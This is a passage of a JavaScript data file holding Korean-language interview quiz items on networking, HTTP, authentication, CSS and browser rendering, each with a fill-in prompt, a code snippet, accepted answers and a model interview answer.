    id: 'net-dns-a-record', topic: 'Network · DNS', prompt: '도메인 이름을 IPv4 주소에 직접 연결하는 DNS 레코드 타입을 쓰시오.',
    code: String.raw`example.com.      300  IN  ( ? )      93.184.216.34
example.com.      300  IN  AAAA   2606:2800:220:1::1
www.example.com.  300  IN  CNAME  example.com.
example.com.      300  IN  MX     10 mail.example.com.`,
    answers: ['A', 'A record', 'A 레코드', 'A레코드'],
    explain: 'A는 IPv4, AAAA는 IPv6, CNAME은 다른 도메인 별칭, MX는 메일 서버 레코드예요.\n면접 답변: A 레코드는 도메인을 IPv4 주소에 매핑하고, AAAA는 IPv6, CNAME은 도메인을 다른 도메인의 별칭으로 연결합니다.',
  },
  {
    id: 'net-url-flow', topic: 'Network · URL 입력 과정', prompt: '브라우저 주소창에 URL을 입력했을 때의 과정에서 빈칸에 들어갈 단계를 쓰시오.',
    code: String.raw`1. URL 파싱 (https://www.shop.com/items)
2. 브라우저/OS 캐시 확인
3. ( ? ) 조회로 www.shop.com 의 IP 주소 획득
4. 해당 IP:443 으로 TCP 3-way handshake
5. TLS handshake
6. HTTP 요청 전송 → 서버 응답
7. HTML 파싱 → DOM/CSSOM → 렌더링`,
    answers: ['DNS', 'DNS 조회', 'Domain Name System', '도메인 네임 시스템'],
    explain: 'TCP 연결을 하려면 IP 주소가 필요하므로, 먼저 DNS로 도메인을 IP로 변환해요.\n면접 답변: URL을 입력하면 브라우저는 먼저 DNS로 도메인의 IP를 알아낸 뒤 TCP 연결과 TLS handshake를 하고 HTTP 요청을 보냅니다. 응답받은 HTML을 파싱해 DOM과 CSSOM을 만들고 렌더 트리, 레이아웃, 페인트를 거쳐 화면에 그립니다.',
  },

  // ---------------- 인증 / 상태 유지 ----------------
  {
    id: 'net-session', topic: 'Web · 인증', prompt: '다음 설명에 해당하는 상태 유지 방식을 쓰시오.',
    code: String.raw`- 로그인 정보는 서버 메모리(또는 Redis 등 저장소)에 저장한다.
- 클라이언트에는 그 정보를 찾을 수 있는 식별자(ID)만 쿠키로 준다.
  예) Set-Cookie: JSESSIONID=8F2A...; HttpOnly
- 서버가 상태를 들고 있으므로 강제 로그아웃이 쉽지만,
  서버를 여러 대로 늘리면 저장소 공유(클러스터링)가 필요하다.`,
    answers: ['세션', 'session', '세션 방식', '세션 인증', 'HttpSession'],
    explain: '세션은 상태를 서버에, 쿠키는 클라이언트에 저장해요. JWT는 서버가 상태를 저장하지 않는(stateless) 토큰 방식이에요.\n면접 답변: 세션 방식은 사용자 정보를 서버에 저장하고 세션 ID만 쿠키로 전달합니다. 서버가 상태를 관리해 보안·통제가 쉽지만, 서버 확장 시 Redis 같은 세션 저장소를 공유해야 합니다.',
  },
  {
    id: 'net-jwt', topic: 'Web · 인증', prompt: '다음 형식의 토큰을 무엇이라 하는지 쓰시오.',
    code: String.raw`eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI0MiIsInJvbGUiOiJVU0VSIn0.Qm9vVm...

- 점(.)으로 구분된 Header.Payload.Signature 세 부분으로 이루어진다.
- Payload는 Base64URL 인코딩일 뿐 암호화가 아니다.
- 서버는 비밀키로 서명만 검증하면 되므로 별도 세션 저장소가 필요 없다.
- Authorization: Bearer <토큰> 형태로 보낸다.`,
    answers: ['JWT', 'JSON Web Token', '제이더블유티', 'JWT 토큰'],
    explain: 'JWT는 자가 수용적(self-contained) 토큰이라 서버가 stateless해져요. 대신 탈취되면 만료 전까지 막기 어려워 Access Token은 짧게, Refresh Token을 따로 둬요.\n면접 답변: JWT는 Header, Payload, Signature로 구성된 토큰으로, 서버는 서명만 검증하면 되므로 세션 저장소 없이 확장하기 쉽습니다. 다만 Payload는 누구나 디코딩할 수 있어 민감 정보를 넣으면 안 되고, 탈취 시 즉시 무효화가 어려워 만료 시간을 짧게 두고 Refresh Token을 함께 사용합니다.',
  },
  {
    id: 'net-jwt-signature', topic: 'Web · 인증', prompt: 'JWT의 세 부분 중, 토큰이 위·변조되지 않았음을 검증하는 데 쓰이는 부분의 이름을 쓰시오.',
    code: String.raw`xxxxx.yyyyy.zzzzz
  │      │      └─ ( ? ) : HMACSHA256(base64(header) + "." + base64(payload), secret)
  │      └──────── Payload : sub, role, exp 등 클레임
  └─────────────── Header  : alg, typ`,
    answers: ['Signature', '서명', '시그니처', '시그너처', '서명부'],
    explain: '누군가 Payload의 role을 ADMIN으로 바꾸면 서명이 맞지 않아 검증에 실패해요.\n면접 답변: Signature는 헤더와 페이로드를 비밀키로 서명한 값으로, 서버는 이를 다시 계산해 비교함으로써 토큰이 변조되지 않았음을 확인합니다.',
  },

  // ---------------- CORS / REST ----------------
  {
    id: 'net-cors', topic: 'Web · CORS', prompt: TERM,
    code: String.raw`프론트엔드 http://localhost:3000 에서
백엔드 http://localhost:8080/api 로 fetch를 보냈더니 콘솔에 다음 오류가 떴다.

Access to fetch at 'http://localhost:8080/api' from origin 'http://localhost:3000'
has been blocked by ... policy: No 'Access-Control-Allow-Origin' header is present.

다른 출처(Origin)의 리소스 요청을 서버가 허용할 수 있게 해 주는 이 정책(메커니즘)의 이름은?`,
    answers: ['CORS', 'Cross-Origin Resource Sharing', '교차 출처 리소스 공유', '교차 출처 자원 공유'],
    explain: '포트가 다르면 다른 출처예요. 브라우저는 기본적으로 SOP(동일 출처 정책)를 따르고, 서버가 Access-Control-Allow-Origin 헤더로 허용해 줘야 응답을 읽을 수 있어요.\n면접 답변: CORS는 다른 출처의 리소스 요청을 서버가 응답 헤더로 허용해 주는 메커니즘입니다. 브라우저의 동일 출처 정책 때문에 생기는 제약이므로, 서버에서 Access-Control-Allow-Origin 등을 설정해 해결합니다.\n꼬리 질문: Origin은 무엇으로 구성되나요? (프로토콜 + 호스트 + 포트)',
  },
  {
    id: 'net-preflight', topic: 'Web · CORS', prompt: 'CORS Preflight 요청에 사용되는 HTTP 메서드를 쓰시오.',
    code: String.raw`fetch('https://api.other.com/posts', {
  method: 'PUT',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify(data),
});

브라우저는 본 요청(PUT)을 보내기 전에 아래와 같은 "사전 요청"을 먼저 보낸다.
??? /posts
Origin: https://my.app.com
Access-Control-Request-Method: PUT`,
    answers: ['OPTIONS'],
    explain: 'Simple Request(GET/HEAD/POST + 단순 헤더)가 아니면 브라우저가 OPTIONS로 preflight를 먼저 보내 허용 여부를 확인해요.\n면접 답변: Preflight는 본 요청 전에 OPTIONS 메서드로 서버가 해당 메서드와 헤더를 허용하는지 확인하는 요청입니다. application/json Content-Type이나 PUT, DELETE 같은 메서드를 쓰면 발생하며, Access-Control-Max-Age로 결과를 캐시할 수 있습니다.',
  },
  {
    id: 'net-rest-stateless', topic: 'Web · REST', prompt: 'REST 아키텍처 제약 조건 중 다음 설명에 해당하는 것을 쓰시오.',
    code: String.raw`서버는 클라이언트의 이전 요청 정보(상태)를 저장하지 않는다.
각 요청은 그 요청을 처리하는 데 필요한 모든 정보(예: 인증 토큰)를 스스로 담고 있어야 한다.
덕분에 어떤 서버가 요청을 받아도 처리할 수 있어 수평 확장이 쉽다.`,
    answers: ['무상태성', '무상태', 'stateless', 'statelessness', '스테이트리스', '무상태성(stateless)'],
    explain: 'REST 제약: Client-Server, Stateless, Cacheable, Uniform Interface, Layered System, (Code on Demand).\n면접 답변: REST의 무상태성은 서버가 클라이언트의 세션 상태를 저장하지 않고 각 요청이 필요한 정보를 모두 담는 것입니다. 이 덕분에 서버를 쉽게 수평 확장할 수 있습니다.\n꼬리 질문: RESTful한 URI 설계 원칙은? (자원은 명사로, 행위는 HTTP 메서드로 표현)',
  },
  {
    id: 'net-rest-uri', topic: 'Web · REST', prompt: '다음 중 REST 설계 원칙에 가장 잘 맞는 API를 골라 번호를 쓰시오.',
    code: String.raw`"42번 회원을 삭제한다"

1) GET    /deleteUser?id=42
2) POST   /users/42/delete
3) DELETE /users/42
4) DELETE /deleteUsers/42`,
    answers: ['3', '3번', '③'],
    explain: 'URI는 자원(명사, 복수형)을 표현하고 행위는 HTTP 메서드로 표현해요. 동사(delete)가 URI에 들어간 1, 2, 4는 부적절해요.\n면접 답변: REST에서는 URI로 자원을, HTTP 메서드로 행위를 표현하므로 DELETE /users/42가 적절합니다. URI에 동사를 넣지 않고 복수 명사를 사용하는 것이 일반적인 규칙입니다.',
  },

  // ---------------- 인프라 ----------------
  {
    id: 'net-lb-l7', topic: 'Network · 로드 밸런서', prompt: '다음 요구를 처리할 수 있는 로드 밸런서는 L4와 L7 중 무엇인지 쓰시오.',
    code: String.raw`- /api/** 요청은 API 서버 그룹으로,
- /images/** 요청은 이미지 서버 그룹으로 보내고 싶다.
- 특정 쿠키 값이나 HTTP 헤더를 보고 분기하고 싶다.`,
    answers: ['L7', 'L7 로드 밸런서', 'L7 로드밸런서', '7계층', 'Layer 7', 'ALB'],
    explain: 'L4는 IP와 포트까지만 보고 분산하고, L7은 URL 경로, 헤더, 쿠키 등 HTTP 내용까지 보고 분산해요.\n면접 답변: URL 경로나 헤더 기반 라우팅은 애플리케이션 계층을 해석해야 하므로 L7 로드 밸런서가 필요합니다. L4는 IP와 포트 기반이라 빠르지만 HTTP 내용을 보고 분기할 수 없습니다.',
  },
  {
    id: 'net-reverse-proxy', topic: 'Network · 프록시', prompt: TERM,
    code: String.raw`[클라이언트들] ── 인터넷 ──> [ ? (예: Nginx) ] ──> [WAS 1]
                                              ├──> [WAS 2]
                                              └──> [WAS 3]

- 서버 앞단에 위치해 클라이언트 요청을 대신 받아 내부 서버로 전달한다.
- 클라이언트는 실제 WAS의 존재를 모른다.
- 로드 밸런싱, SSL 종료, 캐싱, 보안(내부 서버 숨김)에 쓰인다.`,
    answers: ['리버스 프록시', '리버스프록시', 'reverse proxy', '역방향 프록시', '역프록시'],
    explain: '포워드 프록시는 클라이언트 앞에서 클라이언트를 대신(서버가 클라이언트를 모름), 리버스 프록시는 서버 앞에서 서버를 대신(클라이언트가 서버를 모름)해요.\n면접 답변: 리버스 프록시는 서버 앞단에서 요청을 받아 내부 서버로 전달하는 프록시로, 로드 밸런싱과 SSL 종료, 캐싱을 담당하고 내부 서버를 숨깁니다. 포워드 프록시는 반대로 클라이언트 쪽에 위치해 클라이언트를 대신해 외부에 요청합니다.',
  },
  {
    id: 'net-cdn', topic: 'Network · CDN', prompt: TERM,
    code: String.raw`서울에 있는 서버의 이미지·JS·CSS 같은 정적 파일을
전 세계 곳곳의 엣지 서버에 캐시해 두고,
사용자와 지리적으로 가장 가까운 서버에서 응답하게 하는 서비스다.
예) CloudFront, Cloudflare, Akamai`,
    answers: ['CDN', 'Content Delivery Network', '콘텐츠 전송 네트워크', '콘텐츠 전달 네트워크', 'Content Distribution Network'],
    explain: 'CDN은 지연 시간을 줄이고 원본 서버(origin) 부하를 낮춰요.\n면접 답변: CDN은 정적 콘텐츠를 여러 지역의 엣지 서버에 캐시해 사용자와 가까운 곳에서 응답하는 네트워크입니다. 응답 속도가 빨라지고 원본 서버의 트래픽 부담이 줄어듭니다.',
  },
  {
    id: 'net-nat', topic: 'Network · IP', prompt: TERM,
    code: String.raw`집 공유기 안의 노트북(192.168.0.10), 휴대폰(192.168.0.11)은
인터넷에 나갈 때 공유기의 공인 IP(211.x.x.x) 하나로 바뀌어 나간다.
공유기는 어떤 내부 기기의 요청이었는지 변환 테이블에 기록해 두고 응답을 되돌려 준다.
사설 IP ↔ 공인 IP를 변환하는 이 기술은?`,
    answers: ['NAT', 'Network Address Translation', '네트워크 주소 변환', 'PAT', 'NAPT'],
    explain: 'NAT는 IPv4 주소 부족 문제를 완화하고 내부망을 외부에 숨기는 효과도 있어요. 포트까지 변환하는 방식을 PAT(NAPT)라고 해요.\n면접 답변: NAT는 사설 IP를 공인 IP로 변환해 여러 기기가 하나의 공인 IP로 인터넷을 사용하게 하는 기술입니다. IPv4 주소 고갈 문제를 완화하고 내부 네트워크 구조를 외부에 숨길 수 있습니다.',
  },
  {
    id: 'net-arp', topic: 'Network · IP', prompt: TERM,
    code: String.raw`같은 네트워크의 192.168.0.1 로 프레임을 보내려면 상대의 MAC 주소가 필요하다.
"192.168.0.1 가진 사람, MAC 주소 알려 주세요!" 라고 브로드캐스트하고,
해당 호스트가 자신의 MAC 주소로 응답한다.
IP 주소로 MAC 주소를 알아내는 이 프로토콜은?`,
    answers: ['ARP', 'Address Resolution Protocol', '주소 결정 프로토콜', '주소 해석 프로토콜'],
    explain: 'ARP는 IP → MAC, (옛) RARP는 MAC → IP예요. 결과는 ARP 캐시 테이블에 저장돼요.\n면접 답변: ARP는 IP 주소로 같은 네트워크 상 장비의 MAC 주소를 알아내는 프로토콜입니다. 브로드캐스트로 질의하고 해당 IP의 장비가 유니캐스트로 응답하며, 결과를 ARP 캐시에 저장합니다.',
  },
  {
    id: 'net-subnet-hosts', topic: 'Network · 서브넷', prompt: '다음 네트워크에서 호스트에 할당할 수 있는 IP 주소의 개수를 숫자로 쓰시오.',
    code: String.raw`192.168.10.0/24
(서브넷 마스크 255.255.255.0)

단, 네트워크 주소와 브로드캐스트 주소는 호스트에 할당할 수 없다.`,
    answers: ['254', '254개'],
    explain: '/24면 호스트 비트가 8비트 → 2^8 = 256개. 네트워크 주소(.0)와 브로드캐스트 주소(.255)를 빼면 254개예요.\n면접 답변: /24는 앞 24비트가 네트워크 부분이므로 호스트 비트는 8비트, 256개 주소 중 네트워크 주소와 브로드캐스트 주소를 제외한 254개를 호스트에 할당할 수 있습니다.',
  },
  {
    id: 'net-ports', topic: 'Network · 포트', prompt: 'HTTP, HTTPS, SSH, DNS의 기본(well-known) 포트 번호를 순서대로 공백으로 구분해 쓰시오.',
    code: String.raw`HTTP  : ?
HTTPS : ?
SSH   : ?
DNS   : ?`,
    answers: ['80 443 22 53'],
    explain: 'HTTP 80, HTTPS 443, SSH 22, DNS 53. 참고로 FTP 21, SMTP 25, MySQL 3306, Spring Boot 기본 8080이에요.\n면접 답변: HTTP는 80, HTTPS는 443, SSH는 22, DNS는 53번 포트를 사용합니다. 0~1023번은 잘 알려진 포트(well-known port)로 예약되어 있습니다.',
  },
  {
    id: 'net-websocket', topic: 'Web · 실시간 통신', prompt: TERM,
    code: String.raw`GET /chat HTTP/1.1
Host: chat.example.com
Upgrade: ( ? )
Connection: Upgrade

HTTP/1.1 101 Switching Protocols

처음에는 HTTP로 시작했다가 프로토콜을 전환한 뒤,
하나의 TCP 연결로 서버와 클라이언트가 양방향(full-duplex) 실시간 통신을 한다. (채팅, 주식 시세)`,
    answers: ['WebSocket', 'websocket', '웹소켓', 'ws', 'web socket'],
    explain: 'HTTP는 클라이언트가 요청해야 응답이 오지만, 웹소켓은 연결을 유지하며 서버가 먼저 데이터를 보낼 수 있어요. 대안으로 polling, long polling, SSE가 있어요.\n면접 답변: WebSocket은 HTTP Upgrade로 연결을 수립한 뒤 하나의 TCP 연결에서 양방향 실시간 통신을 하는 프로토콜입니다. 폴링처럼 반복 요청할 필요가 없어 채팅이나 실시간 알림에 적합합니다.',
  },
  {
    id: 'net-no-store', topic: 'HTTP · 캐시', prompt: '다음 요구에 맞는 Cache-Control 지시어를 쓰시오.',
    code: String.raw`은행 계좌 잔액 페이지 응답은
브라우저든 중간 프록시든 어디에도 절대 저장(캐시)되면 안 된다.

Cache-Control: ( ? )

(참고: no-cache는 "저장은 하되 쓰기 전에 매번 서버에 검증하라"는 뜻이다)`,
    answers: ['no-store', 'nostore', 'no store'],
    explain: 'no-store는 저장 자체 금지, no-cache는 저장은 하되 매번 재검증, max-age=N은 N초 동안 신선, private는 브라우저에만 저장이에요.\n면접 답변: 민감한 데이터는 Cache-Control: no-store로 어디에도 캐시되지 않게 합니다. 이름 때문에 헷갈리는 no-cache는 캐시는 저장하되 사용 전 서버에 재검증하라는 의미입니다.',
  },
  {
    id: 'net-etag', topic: 'HTTP · 캐시', prompt: '빈칸에 들어갈 요청 헤더 이름을 쓰시오.',
    code: String.raw`[첫 응답]
HTTP/1.1 200 OK
ETag: "v7-9f3a"
Cache-Control: no-cache

[캐시 재검증 요청]
GET /app.js
( ? ): "v7-9f3a"

[응답]
HTTP/1.1 304 Not Modified`,
    answers: ['If-None-Match', 'IfNoneMatch', 'If None Match'],
    explain: 'ETag는 If-None-Match와, Last-Modified는 If-Modified-Since와 짝을 이뤄요. 값이 같으면 304, 다르면 200과 새 본문을 줘요.\n면접 답변: 브라우저는 저장된 ETag를 If-None-Match 헤더에 담아 재검증 요청을 보냅니다. 서버의 ETag와 같으면 304로 본문 없이 응답해 전송량을 줄입니다.',
  },
];

const web = [
  // ---------------- HTML ----------------
  {
    id: 'web-doctype', topic: 'HTML · 기본', prompt: 'HTML 문서 맨 첫 줄에 써서 브라우저가 표준 모드로 렌더링하도록 하는 선언을 쓰시오.',
    code: String.raw`( ? )
<html lang="ko">
  <head><meta charset="UTF-8"><title>Shop</title></head>
  <body>...</body>
</html>

이 선언이 없으면 브라우저는 옛날 방식인 쿼크 모드(Quirks Mode)로 렌더링할 수 있다.`,
    answers: ['<!DOCTYPE html>', '<!doctype html>', 'DOCTYPE', '!DOCTYPE', 'DOCTYPE html', '문서 타입 선언', '문서형 선언'],
    explain: '<!DOCTYPE html>은 태그가 아니라 문서 타입 선언이에요. 없으면 쿼크 모드로 박스 모델 등이 다르게 계산될 수 있어요.\n면접 답변: <!DOCTYPE html>은 이 문서가 HTML5 표준을 따른다고 브라우저에 알리는 선언입니다. 생략하면 브라우저가 쿼크 모드로 렌더링해 레이아웃이 브라우저마다 다르게 보일 수 있습니다.',
  },
  {
    id: 'web-semantic', topic: 'HTML · 시맨틱', prompt: TERM,
    code: String.raw`<div class="header">, <div class="nav"> 처럼 div만 쓰는 대신
<header>, <nav>, <main>, <article>, <section>, <footer> 처럼
태그 이름 자체가 콘텐츠의 의미를 나타내도록 작성하는 것.
검색 엔진 최적화(SEO)와 스크린 리더 접근성에 유리하다.`,
    answers: ['시맨틱 태그', '시맨틱 마크업', '시맨틱', '시맨틱 HTML', 'semantic', 'semantic tag', 'semantic tags', 'semantic html', 'semantic markup', '의미론적 태그', '시멘틱 태그', '시멘틱'],
    explain: '시맨틱 태그는 브라우저·검색엔진·보조기기가 문서 구조를 이해하게 해 줘요.\n면접 답변: 시맨틱 태그는 header, nav, article처럼 의미를 가진 태그로 문서 구조를 표현하는 것입니다. 코드 가독성이 좋아지고 검색 엔진과 스크린 리더가 콘텐츠를 더 잘 이해해 SEO와 접근성이 향상됩니다.',
  },
  {
    id: 'web-article', topic: 'HTML · 시맨틱', prompt: '다음 설명에 가장 알맞은 HTML5 시맨틱 태그 이름을 쓰시오.',
    code: String.raw`블로그 글 한 편, 뉴스 기사 하나, 댓글 하나처럼
페이지에서 떼어 내 다른 곳(RSS 등)에 그대로 배포해도
독립적으로 의미가 완결되는 콘텐츠를 감싸는 태그.

<( ? )>
  <h2>스프링 트랜잭션 정리</h2>
  <p>...</p>
</( ? )>`,
    answers: ['article', '<article>'],
    explain: 'section은 주제별 묶음(독립 배포는 어려움), article은 독립적으로 완결된 콘텐츠, aside는 부가 정보예요.\n면접 답변: article은 블로그 글이나 뉴스 기사처럼 독립적으로 배포해도 의미가 통하는 콘텐츠에 사용하고, section은 문서 안에서 주제별로 영역을 나눌 때 사용합니다.',
  },
  {
    id: 'web-inline', topic: 'CSS · display', prompt: 'span, a, strong 같은 요소의 기본 display 값을 쓰시오.',
    code: String.raw`- 줄바꿈 없이 옆으로 나란히 배치된다.
- 콘텐츠 크기만큼만 영역을 차지한다.
- width, height 속성이 적용되지 않는다.
- 위·아래 margin이 레이아웃에 반영되지 않는다.

(반대로 div, p, h1 은 block 이다)`,
    answers: ['inline', '인라인'],
    explain: 'block은 한 줄 전체 차지·width/height 적용, inline은 내용만큼·width/height 무시, inline-block은 옆으로 배치되면서 width/height 적용이에요.\n면접 답변: span 같은 인라인 요소는 콘텐츠 크기만큼만 차지하며 줄바꿈 없이 배치되고 width와 height가 적용되지 않습니다. 크기 지정이 필요하면 inline-block으로 바꿉니다.',
  },

  // ---------------- CSS ----------------
  {
    id: 'web-border-box', topic: 'CSS · 박스 모델', prompt: '빈칸에 들어갈 box-sizing 값을 쓰시오.',
    code: String.raw`.card {
  box-sizing: ( ? );
  width: 300px;
  padding: 20px;
  border: 2px solid #ccc;
}

요구사항: padding과 border를 넣어도 .card의 화면상 전체 너비가 정확히 300px 이어야 한다.`,
    answers: ['border-box', 'borderbox', 'border box'],
    explain: 'content-box(기본)는 width가 콘텐츠 너비라 padding·border가 더해지고, border-box는 width에 padding·border까지 포함돼요.\n면접 답변: box-sizing: border-box를 쓰면 width에 padding과 border가 포함되어 지정한 크기 그대로 렌더링됩니다. 레이아웃 계산이 쉬워서 많은 프로젝트가 전역으로 border-box를 적용합니다.',
  },
  {
    id: 'web-box-width', topic: 'CSS · 박스 모델', prompt: '다음 요소가 화면에서 차지하는 전체 가로 폭(margin 제외)을 px 단위 숫자로 쓰시오.',
    code: String.raw`.box {
  box-sizing: content-box;
  width: 200px;
  padding: 20px;
  border: 5px solid black;
  margin: 10px;
}`,
    answers: ['250', '250px'],
    explain: 'content-box: 200(content) + 20×2(padding) + 5×2(border) = 250px. margin까지 포함하면 270px이지만 문제는 margin 제외예요.\n면접 답변: 박스 모델은 content, padding, border, margin으로 구성되고, content-box에서는 width가 content 영역만 의미하므로 200 + 40 + 10 = 250px이 됩니다.',
  },
  {
    id: 'web-specificity', topic: 'CSS · 우선순위', prompt: '다음 HTML에서 "안녕" 글자의 최종 색상을 쓰시오.',
    code: String.raw`<style>
  #main p   { color: green; }
  .txt.big  { color: blue; }
  p.txt     { color: red; }
  p         { color: black; }
</style>

<div id="main">
  <p class="txt big">안녕</p>
</div>`,
    answers: ['green', '초록', '초록색', '녹색'],
    explain: '명시도: #main p = (1,0,1), .txt.big = (0,2,0), p.txt = (0,1,1), p = (0,0,1). ID 선택자가 하나라도 있으면 클래스가 여러 개여도 이겨요. 인라인 style > ID > 클래스/속성/가상클래스 > 태그 순이고, !important가 가장 강해요.\n면접 답변: CSS 명시도는 인라인 스타일, ID, 클래스, 태그 순으로 가중치가 높고, 상위 단계가 하나라도 많으면 하위 개수와 상관없이 이깁니다. 명시도가 같으면 나중에 선언된 규칙이 적용됩니다.',
  },
  {
    id: 'web-position-absolute', topic: 'CSS · position', prompt: '빈칸에 들어갈 position 값을 쓰시오.',
    code: String.raw`.card   { position: relative; }
.badge  { position: ( ? ); top: 8px; right: 8px; }

- .badge는 일반 문서 흐름에서 빠져서 다른 요소 배치에 영향을 주지 않는다.
- 기준점은 static이 아닌 가장 가까운 조상(.card)이다.`,
    answers: ['absolute'],
    explain: 'relative: 원래 자리 기준 이동(흐름 유지), absolute: 가장 가까운 positioned 조상 기준(흐름에서 제거), fixed: 뷰포트 기준, sticky: 스크롤 위치에 따라 relative↔fixed처럼 동작.\n면접 답변: absolute는 요소를 문서 흐름에서 제거하고 static이 아닌 가장 가까운 조상을 기준으로 배치합니다. 그래서 부모에 position: relative를 주고 자식에 absolute를 주는 패턴을 자주 씁니다.',
  },
  {
    id: 'web-position-sticky', topic: 'CSS · position', prompt: '다음 동작을 구현하는 position 값을 쓰시오.',
    code: String.raw`.table-header { position: ( ? ); top: 0; }

평소에는 일반 요소처럼 제자리에 있다가,
스크롤해서 화면 위쪽 끝(top: 0)에 닿으면 그 자리에 붙어서 따라온다.
부모 요소 영역을 벗어나면 다시 함께 스크롤되어 사라진다.`,
    answers: ['sticky'],
    explain: 'fixed는 항상 뷰포트에 고정되지만, sticky는 임계점 전에는 relative처럼, 지난 후에는 fixed처럼 동작하고 부모 영역 안에서만 유효해요.\n면접 답변: position: sticky는 스크롤 위치가 임계점에 도달하기 전에는 일반 흐름대로, 도달하면 고정되는 방식입니다. fixed와 달리 부모 컨테이너 범위 안에서만 고정됩니다.',
  },
  {
    id: 'web-flex-justify', topic: 'CSS · Flexbox', prompt: '빈칸에 들어갈 CSS 속성 이름을 쓰시오.',
    code: String.raw`.nav {
  display: flex;            /* flex-direction: row (기본) */
  ( ? ): space-between;     /* 가로(주축) 방향으로 양 끝 정렬 */
  align-items: center;      /* 세로(교차축) 방향 가운데 정렬 */
}`,
    answers: ['justify-content', 'justifycontent', 'justify content'],
    explain: 'justify-content는 주축(main axis), align-items는 교차축(cross axis) 정렬이에요. flex-direction: column이면 주축이 세로로 바뀌어요.\n면접 답변: Flexbox에서 justify-content는 주축 방향, align-items는 교차축 방향 정렬을 담당합니다. 기본 주축은 가로이며 flex-direction을 column으로 바꾸면 두 축이 뒤바뀝니다.',
  },

  // ---------------- 렌더링 ----------------
  {
    id: 'web-render-tree', topic: 'Browser · 렌더링', prompt: '브라우저 렌더링 과정에서 빈칸에 들어갈 단계를 쓰시오.',
    code: String.raw`HTML 파싱 → DOM 트리
CSS 파싱  → CSSOM 트리
        ↓ 결합
     ( ? )          ← 화면에 실제로 보일 노드만 포함 (display:none 제외)
        ↓
   Layout (Reflow)  ← 위치·크기 계산
        ↓
   Paint → Composite`,
    answers: ['렌더 트리', '렌더트리', 'render tree', 'rendertree', '렌더링 트리'],
    explain: 'DOM + CSSOM = 렌더 트리. display:none 요소는 렌더 트리에 없고, visibility:hidden 요소는 공간을 차지하므로 포함돼요.\n면접 답변: 브라우저는 HTML로 DOM, CSS로 CSSOM을 만든 뒤 둘을 합쳐 화면에 표시될 요소만 담은 렌더 트리를 생성합니다. 이후 레이아웃으로 위치와 크기를 계산하고 페인트와 합성을 거쳐 화면에 그립니다.',
  },
  {
    id: 'web-reflow', topic: 'Browser · 렌더링', prompt: TERM,
    code: String.raw`el.style.width = '500px';
el.style.marginTop = '20px';
container.appendChild(newItem);

요소의 크기나 위치, 구조가 바뀌어서
브라우저가 레이아웃(각 요소의 위치와 크기)을 처음부터 다시 계산하는 과정.
비용이 커서 반복 발생하면 성능이 떨어진다.`,
    answers: ['리플로우', 'reflow', '레이아웃', 'layout', '리레이아웃', 'relayout'],
    explain: '리플로우(레이아웃)가 일어나면 뒤따라 리페인트도 일어나요. 색상만 바꾸면 리페인트만, transform/opacity는 합성(composite)만으로 처리될 수 있어요.\n면접 답변: 리플로우는 요소의 크기나 위치가 바뀌어 레이아웃을 다시 계산하는 과정이고, 리페인트는 색상처럼 레이아웃과 무관한 스타일이 바뀌어 다시 그리는 과정입니다. 리플로우가 비용이 더 크므로 DOM 변경을 모아서 처리하거나 transform을 활용해 최소화합니다.',
  },
  {
    id: 'web-repaint', topic: 'Browser · 렌더링', prompt: '다음 코드 실행 시 리플로우 없이 일어나는 렌더링 과정을 쓰시오. (리플로우 / 리페인트 중 택1)',
    code: String.raw`button.style.backgroundColor = 'tomato';
button.style.color = 'white';

크기와 위치는 그대로이고 색상만 바뀌었다.`,
    answers: ['리페인트', 'repaint', '리페인팅', 'repainting', '페인트', 'paint'],
    explain: 'background-color, color, visibility 같은 속성은 레이아웃에 영향을 주지 않으므로 리플로우 없이 리페인트만 발생해요.\n면접 답변: 색상처럼 레이아웃과 무관한 속성이 바뀌면 위치 계산 없이 다시 그리는 리페인트만 일어납니다. 리플로우보다 비용이 작습니다.',
  },
  {
    id: 'web-defer', topic: 'Browser · script 로딩', prompt: '빈칸에 들어갈 script 속성을 쓰시오.',
    code: String.raw`<head>
  <script src="vendor.js" ( ? )></script>
  <script src="app.js"    ( ? )></script>
</head>

요구사항
- HTML 파싱을 멈추지 않고 병렬로 다운로드한다.
- HTML 파싱이 모두 끝난 뒤(DOMContentLoaded 직전)에 실행한다.
- vendor.js → app.js 순서대로 실행되는 것이 보장되어야 한다.`,
    answers: ['defer'],
    explain: '일반 script는 다운로드·실행 동안 파싱을 멈춰요. async는 다운로드 완료 즉시 실행(순서 보장 X), defer는 파싱 완료 후 문서 순서대로 실행(순서 보장 O)이에요.\n면접 답변: defer는 스크립트를 파싱과 병렬로 내려받고 HTML 파싱이 끝난 뒤 작성 순서대로 실행합니다. DOM에 의존하거나 서로 의존 관계가 있는 스크립트에 적합합니다.',
  },
  {
    id: 'web-async-script', topic: 'Browser · script 로딩', prompt: '빈칸에 들어갈 script 속성을 쓰시오.',
    code: String.raw`<script src="analytics.js" ( ? )></script>

- HTML 파싱과 병렬로 다운로드한다.
- 다운로드가 끝나는 즉시 (파싱 도중이라도) 실행한다.
- 여러 개일 경우 실행 순서가 보장되지 않는다.
- 다른 스크립트·DOM에 의존하지 않는 광고, 통계 스크립트에 적합하다.`,
    answers: ['async'],
    explain: 'async는 받는 즉시 실행하므로 순서가 중요하지 않은 독립 스크립트에 써요.\n면접 답변: async는 병렬 다운로드 후 완료되는 즉시 실행하므로 실행 순서가 보장되지 않습니다. 그래서 다른 코드에 의존하지 않는 분석·광고 스크립트에 사용합니다.',
  },

  // ---------------- 이벤트 ----------------
  {
    id: 'web-bubbling', topic: 'JS · 이벤트', prompt: TERM,
    code: String.raw`<div id="outer">
  <button id="btn">클릭</button>
</div>

outer.addEventListener('click', () => console.log('outer'));
btn.addEventListener('click', () => console.log('btn'));

버튼을 클릭하면 btn → outer 순서로 출력된다.
이벤트가 발생한 요소에서 시작해 부모 요소로 거슬러 올라가며 전파되는 현상은?`,
    answers: ['이벤트 버블링', '버블링', 'bubbling', 'event bubbling', '이벤트버블링'],
    explain: '이벤트 전파는 캡처링(위→아래) → 타깃 → 버블링(아래→위) 3단계예요. addEventListener의 기본은 버블링 단계에서 실행돼요.\n면접 답변: 이벤트 버블링은 하위 요소에서 발생한 이벤트가 상위 요소로 전파되는 현상입니다. 반대로 위에서 아래로 내려가는 것은 캡처링이며, addEventListener의 세 번째 인자를 true로 주면 캡처링 단계에서 처리할 수 있습니다.',
  },
  {
    id: 'web-capturing', topic: 'JS · 이벤트', prompt: '이벤트 전파 3단계 중 빈칸에 들어갈 단계의 이름을 쓰시오.',
